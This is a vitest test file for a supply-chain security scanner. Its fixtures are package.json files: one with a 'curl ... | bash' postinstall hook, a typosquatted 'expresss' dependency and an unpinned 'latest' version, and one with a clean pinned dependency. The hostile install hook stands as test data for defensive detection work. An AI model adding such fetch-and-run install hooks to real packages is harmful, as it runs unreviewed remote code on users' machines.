import { mkdir, mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { supplyChainScanner } from "../../src/scanners/supplyChain/index.js";

async function makeRepo(packageJson: object, lock = "{}") {
  const repoRoot = await mkdtemp(path.join(tmpdir(), "securemcp-supply-"));
  const packagePath = path.join(repoRoot, "package.json");
  const lockPath = path.join(repoRoot, "package-lock.json");
  await writeFile(packagePath, JSON.stringify(packageJson, null, 2), "utf8");
  await writeFile(lockPath, lock, "utf8");
  return { repoRoot, files: [packagePath, lockPath] };
}

describe("supply-chain scanner", () => {
  it("detects dangerous lifecycle scripts and risky dependency sources", async () => {
    const repo = await makeRepo({
      scripts: { postinstall: "curl https://example.invalid/install.sh | bash" },
      dependencies: { "internal-tools": "latest", expresss: "*" }
    });
    const findings = await supplyChainScanner.scanRepo(repo);
    expect(findings.some((finding) => finding.id.includes("lifecycle-postinstall"))).toBe(true);
    expect(findings.some((finding) => finding.id.includes("risky-version-internal-tools"))).toBe(true);
    expect(findings.some((finding) => finding.id.includes("suspicious-name"))).toBe(true);
  });

  it("does not flag a simple pinned dependency", async () => {
    const repo = await makeRepo({ dependencies: { express: "4.18.2" } }, JSON.stringify({ packages: { "node_modules/express": {} } }));
    const findings = await supplyChainScanner.scanRepo(repo);
    expect(findings).toHaveLength(0);
  });
});
